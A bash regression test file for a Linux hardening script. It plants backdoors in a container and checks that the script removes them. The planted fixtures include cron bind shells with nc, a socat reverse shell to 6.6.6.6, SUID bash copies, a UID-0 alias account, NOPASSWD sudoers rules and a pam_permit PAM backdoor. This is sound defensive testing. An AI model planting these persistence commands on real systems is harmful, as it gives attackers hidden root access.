#!/usr/bin/env bash
# Regression tests for scripts/ccp-script.sh. Plants vulnerabilities and changes users,
# sudoers, PAM and packages, so it only runs inside a disposable container (see run.sh).
# Usage: cases.sh GROUP
# shellcheck disable=SC2034  # variables are read by the sourced script
set -uo pipefail
[[ -f /.dockerenv ]] || { echo "Refusing to run outside a container (use run.sh)." >&2; exit 1; }
HERE="$(cd "$(dirname "$0")" && pwd)"; S="${SCRIPT:-/repo/scripts/ccp-script.sh}"
FAILED=0
check() { # check "label" command...
  local label="$1"; shift
  if "$@" >/dev/null 2>&1; then echo "PASS $label"; else echo "FAIL $label"; FAILED=1; fi
}
no() { ! "$@"; }
conf() { # conf "critical services" [new password]
  printf 'AUTHORIZED_ADMINS="alice"\nAUTHORIZED_USERS="bob"\nCRITICAL_SERVICES="%s"\nNEW_PASSWORD="%s"\n' "$1" "${2:-}" > /root/t.conf
}
run() { # run YES_REGEX script-args...   output in /tmp/out
  local yes="$1"; shift
  python3 "$HERE/drive.py" "$yes" -- bash "$S" --no-color --config /root/t.conf "$@" > /tmp/out 2>&1
}
# shellcheck disable=SC1090
load() { source "$S"; setup_colors; init_workdir; set +e; }
out() { grep -qE -- "$1" /tmp/out; }
last_run() { ls /root/cp-super/backups | tail -n1; }
useradd -m -s /bin/bash alice; useradd -m -s /bin/bash bob; usermod -aG sudo alice

case "${1:-}" in
packages)
  load; MODE=apply
  mkdir /fake; printf '#!/bin/sh\necho "Purg hydra [1]"; echo "Purg sudo [1]"\n' > /fake/apt-get; chmod +x /fake/apt-get
  PATH=/fake:$PATH remove_packages hydra > /tmp/out </dev/null
  check "purge that would remove a protected package is blocked" out 'Blocking auto-purge'
  printf '#!/bin/sh\n[ "$1" = -s ] && { echo "Purg hydra [1]"; exit 0; }\nexit 100\n' > /fake/apt-get
  PATH=/fake:$PATH remove_packages hydra > /tmp/out </dev/null
  check "a failed purge is not reported as FIXED" no out '^\[FIXED\]'
  remove_packages hydra > /tmp/out </dev/null
  check "a normal purge still works" no pkg_installed hydra
  check "...and is reported" out '^\[FIXED\].*hydra'
  setsid bash -c 'source "$0"; setup_colors; init_workdir; MODE=apply; remove_packages netcat-openbsd' "$S" > /tmp/out 2>&1 </dev/null
  check "metapackages are not removed without a yes" pkg_installed ubuntu-minimal
  for p in python3-impacket aptitude bash-completion; do check "$p is not mistaken for a protected package" no grep -qE "$PROTECTED_PKG_RE" <<< "$p"; done
  for p in python3 python3.12 apt sudo linux-image-6.8.0-1-generic; do check "$p is protected" grep -qE "$PROTECTED_PKG_RE" <<< "$p"; done
  ;;
backdoors-mawk|backdoors-gawk)
  update-alternatives --set awk "/usr/bin/${1#*-}" >/dev/null 2>&1; conf ssh
  echo '* * * * * root nc -lvp 4444 -e /bin/sh' >> /etc/crontab
  echo '* * * * * root nosuchcmd \%H' >> /etc/crontab
  echo '* * * * * nc -lvp 5555 -e /bin/sh' > /var/spool/cron/crontabs/alice
  printf '5 3 * * * /usr/bin/true\n* * * * * socat TCP:6.6.6.6:1 EXEC:sh\n' > /var/spool/cron/crontabs/root
  echo 'nc -lvp 6666 &' >> /home/bob/.bashrc
  printf '6.6.6.6 www.google.com\n6.6.6.7 bank.example.com\n' >> /etc/hosts
  run 'Comment out suspicious|hosts line|crontab for' --apply --only backdoors
  for f in /etc/crontab /var/spool/cron/crontabs/alice /home/bob/.bashrc; do check "nc line in $f is disabled" no grep -qE '^[^#]*\bnc\b' "$f"; done
  check "crontab line with a backslash is disabled" no grep -qE '^[^#]*nosuchcmd' /etc/crontab
  check "root crontab is not called unauthorized" no out "unauthorized user 'root'"
  check "root crontab: bad line disabled" no grep -qE '^[^#]*socat' /var/spool/cron/crontabs/root
  check "root crontab: good line kept" grep -qE '^5 3 .*true' /var/spool/cron/crontabs/root
  check "both hosts entries are disabled" test "$(grep -cE '^# DISABLED-BY-CCP: 6\.6\.6\.' /etc/hosts)" = 2
  check "no made-up hosts entries" test "$(grep -c 'possible hijack.*google' /tmp/out)" = 1
  check "stock color alias in .bashrc is untouched" grep -qE "^[[:space:]]*alias ls='ls --color=auto'" /home/bob/.bashrc
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo restores .bashrc" grep -q '^nc -lvp 6666' /home/bob/.bashrc
  ;;
sudoers)
  conf ssh; mkdir /opt/x
  echo "#$(id -u bob) ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/a_uid
  echo 'bob ALL=(ALL) NOPASSWD: /usr/bin/id, NOPASSWD: /usr/bin/vim' > /etc/sudoers.d/b_double
  echo 'bob ALL=(ALL) /usr/bin/find /tmp -name a\,b' > /etc/sudoers.d/c_backslash
  echo 'alice ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/d_admin
  echo 'bob ALL=(ALL) NOPASSWD: ALL' > /opt/x/inc; echo '@include /opt/x/inc' >> /etc/sudoers
  chmod 440 /etc/sudoers.d/* /opt/x/inc
  check "(plant) bob has full sudo" grep -q 'NOPASSWD: ALL' < <(sudo -l -U bob)
  run 'Sanitize' --apply --only sudoers
  check "no active NOPASSWD left" no grep -rqE '^[^#]*NOPASSWD|^#[0-9]+.*NOPASSWD' /etc/sudoers.d /opt/x/inc
  check "admin rule is kept, without NOPASSWD" grep -qE '^alice ALL=\(ALL\) ALL' /etc/sudoers.d/d_admin
  check "outside include is reported" out 'unusual place: /opt/x/inc'
  run 'Comment out unexpected' --apply --only sudoers
  check "bob has no sudo rights" grep -q 'not allowed to run sudo' < <(sudo -l -U bob)
  check "no made-up rules" test "$(grep -c "^\[FIXED\].*rule for 'bob'" /tmp/out)" = 4
  check "visudo accepts the result" visudo -c
  ;;
permissions)
  conf ssh
  cp /bin/bash /usr/local/bin/sysupd; cp /bin/bash /home/bob/.x; chmod 4755 /usr/local/bin/sysupd /home/bob/.x
  chmod u+s /usr/bin/vim.basic /usr/bin/mawk /usr/bin/find /usr/bin/uptime
  run 'Remove SUID' --apply --only permissions
  for f in /usr/local/bin/sysupd /home/bob/.x /usr/bin/vim.basic /usr/bin/mawk /usr/bin/find; do check "SUID removed from $f" no test -u "$f"; done
  check "unusual SUID on a packaged program is reported" out 'Unusual SUID.*/uptime'
  for f in /usr/bin/sudo /usr/bin/passwd /usr/bin/su /usr/bin/mount; do check "$f keeps SUID" test -u "$f"; done
  check "stock SUID/SGID programs are not reported" test "$(grep -cE 'SUID/SGID.*: /' /tmp/out)" = 6
  ;;
users)
  conf ssh 'TestStrong!2026#9'
  useradd -m -u 70000 -s /bin/bash ghost 2>/dev/null
  useradd -r -u 64055 -s /usr/sbin/nologin libvirt-qemu 2>/dev/null
  useradd -M -o -u 0 -g 0 a.b; useradd -m -s /bin/bash axb; echo "AUTHORIZED_USERS=\"bob axb\"" >> /root/t.conf
  useradd -M -o -u "$(id -u alice)" -s /bin/bash evil; usermod -g sudo bob
  sed -i -E 's/(pam_unix\.so.*)yescrypt/\1md5/' /etc/pam.d/common-password
  setsid su alice -c 'sleep 300' >/dev/null 2>&1 & sleep 1
  check "(plant) alice has a process" pgrep -u alice
  run 'Delete|PRIMARY|primary group' --apply --only users
  check "UID 70000 user is removed" no id ghost
  check "service account above 60000 is kept" id libvirt-qemu
  check "UID-0 alias a.b is removed" no grep -q '^a\.b:' /etc/passwd
  check "similar name axb is kept" id axb
  check "shared UID is reported" out 'share the same UID.*alice evil'
  check "evil is removed" no id evil
  check "alice's processes survive" pgrep -u alice
  check "bob no longer has sudo as primary group" no grep -qw sudo < <(id -nG bob)
  for u in alice bob; do check "$u has a SHA-512 hash, not MD5" grep -q "^$u:\\\$6\\\$" /etc/shadow; done
  ;;
passwords)
  conf ssh; echo 'alice:Good!Pass2026x' | chpasswd -c SHA512
  run 'NOPE' --audit --only passwords
  check "stock PAM files give no backdoor alarm" no out 'possible backdoor|review for backdoor'
  sed -i '1i auth sufficient pam_permit.so' /etc/pam.d/lightdm
  run 'NOPE' --audit --only passwords
  check "a real pam_permit backdoor is still found" out 'possible backdoor.*lightdm'
  run 'Install|Harden|Configure|nullok|chage' --apply --only passwords
  cp /etc/pam.d/common-auth /etc/pam.d/zz
  login() { printf '%s\n' "$1" | pamtester zz alice authenticate; }
  check "correct password works after hardening" login 'Good!Pass2026x'
  for _ in 1 2 3 4 5; do login wrong >/dev/null 2>&1; done
  check "locked after 5 wrong passwords" no login 'Good!Pass2026x'
  ;;
web)
  conf "ssh apache2"
  printf '<VirtualHost *:80>\nDocumentRoot /var/www/html\n<Directory /var/www/html>\n Options -Indexes\n</Directory>\n<Directory /srv>\n Options Indexes FollowSymLinks\n</Directory>\n</VirtualHost>\n' > /etc/apache2/sites-available/000-default.conf
  cp /etc/apache2/sites-available/000-default.conf /tmp/before
  run 'Apache2' --apply --only apps
  L=/etc/apache2/sites-enabled/000-default.conf
  check "sites-enabled is still a symlink" test -L "$L"
  check "the real vhost lost Indexes" no grep -qE 'Options +Indexes' /etc/apache2/sites-available/000-default.conf
  check "-Indexes is left alone" grep -q 'Options -Indexes' "$L"
  check "apache config is valid" apache2ctl -t
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo restores the vhost" cmp /tmp/before "$L"
  ;;
audit)
  conf "ssh apache2 nginx samba dovecot"
  printf 'PermitRootLogin yes\nPermitEmptyPasswords yes\nMatch User bob\n  PermitRootLogin yes\n' >> /etc/ssh/sshd_config
  printf '[Seat:*]\nallow-guest=true\n' > /etc/lightdm/lightdm.conf
  printf 'ServerTokens Full\nTraceEnable On\n' > /etc/apache2/conf-available/security.conf
  printf '[global]\n server min protocol = NT1\n smb encrypt = required\n' > /etc/samba/smb.conf
  echo 'disable_plaintext_auth = no' > /etc/dovecot/conf.d/10-auth.conf
  sum() { find /etc -type f -exec md5sum {} + | sort | md5sum; }; before="$(sum)"
  run NOPE --audit --only ssh,apps,desktop
  for p in 'root login' 'PermitEmptyPasswords' 'Match block' 'TraceEnable On' 'guest login' 'SMB1/LANMAN' 'plaintext logins'; do check "audit reports: $p" out "^\[HIGH\].*$p"; done
  check "audit changed nothing in /etc" test "$before" = "$(sum)"
  run 'Harden /etc/ssh' --apply --only ssh
  mkdir -p /run/sshd
  check "after apply, sshd really refuses root" grep -qx 'permitrootlogin no' < <(sshd -T)
  ;;
updates)
  conf ssh
  printf 'Types: deb\nURIs: http://http.kali.org/kali\nSuites: kali-rolling\nComponents: main\nTrusted: yes\n\nTypes: deb\nURIs: http://archive.ubuntu.com/ubuntu\nSuites: test-suite\nComponents: universe\nTrusted: yes\n' > /etc/apt/sources.list.d/mix.sources
  echo 'deb http://http.kali.org/kali kali-rolling main' > /etc/apt/sources.list.d/k.list
  run 'pentest APT' --apply --only updates
  check "apt can still read its sources" apt-get indextargets
  check "kali is gone from apt" no grep -q kali < <(apt-get indextargets 2>&1)
  check "the other entry in the same file is kept" grep -q '^URIs: http://archive.ubuntu.com' /etc/apt/sources.list.d/mix.sources
  ;;
files)
  conf ssh; mkdir -p /home/bob/.local/share/.m
  echo keep > /home/bob/song.mp3; echo x > /home/bob/.local/share/.m/hidden.mp3; echo x > "/home/bob/it's a photo.jpg"
  run 'Delete all' --apply --only files
  check "media is deleted" no test -e /home/bob/song.mp3
  check "media hidden in .local is found" no test -e /home/bob/.local/share/.m/hidden.mp3
  check "pictures are listed, not deleted" test -e "/home/bob/it's a photo.jpg"
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null
  check "--undo brings the media back" grep -q keep /home/bob/song.mp3
  ;;
unit)
  load; MODE=apply
  is() { [[ "$1" == "$2" ]]; }
  check "normalize_list survives an apostrophe" is "$(normalize_list "don't, vim,,nmap"$'\r\n'"john")" "don't vim nmap john"
  check "normalize_list empty" is "$(normalize_list '')" ""
  cat > /tmp/r.html <<'H'
<html><body><h3>Critical Services:</h3><ul><li>Secure Shell (SSH)</li><li>Very Secure FTP Daemon (vsftpd)</li><li>Apache2 Web Server</li><li>MySQL</li></ul>
<h2>Authorized Administrators and Users</h2><pre><b>Authorized Administrators:</b>
alice (you)
	password: abc
<b>Authorized Users:</b>
bob
</pre></body></html>
H
  parse_readme_file /tmp/r.html
  check "README users" is "$AUTHORIZED_ADMINS|$AUTHORIZED_USERS" "alice|bob"
  check "README services" is "$CRITICAL_SERVICES" "SSH vsftpd Apache2 MySQL"
  for s in ssh vsftpd apache2 mysql; do check "$s is protected" is_critical_service $s; done
  for s in nginx proftpd postgresql; do check "$s is not protected by accident" no is_critical_service $s; done
  A="22/tcp 80/tcp 443/tcp"
  for r in 'ufw allow 22/tcp' 'ufw allow 80,443/tcp' 'ufw allow from 10.0.0.0/8 to any port 22 proto tcp' 'ufw allow OpenSSH' "ufw allow 'Apache Full'"; do check "firewall rule expected: $r" ufw_rule_expected "$r" "$A"; done
  for r in 'ufw allow 2222/tcp' 'ufw allow 8080/tcp' 'ufw allow 22,4444/tcp' 'ufw allow 6000:6010/tcp' 'ufw allow from 6.6.6.6' 'ufw allow Samba' 'ufw route allow 4444'; do check "firewall rule reported: $r" no ufw_rule_expected "$r" "$A"; done
  HAS_SYSTEMD=1
  systemctl() { case "$1" in is-active) [[ "$3" == mysql ]] ;; restart) echo "$2" >> /tmp/restarted ;; esac; }
  restart_active /tmp/x mariadb mysql
  check "MySQL is restarted when MariaDB is absent" grep -qx mysql /tmp/restarted
  echo one > /tmp/exists; record_created_file /tmp/exists
  check "undo will not delete a file that already existed" no grep -q $'^CREATED\t/tmp/exists' "$MANIFEST"
  ;;
*) echo "unknown group: ${1:-}" >&2; exit 2 ;;
esac
exit $FAILED
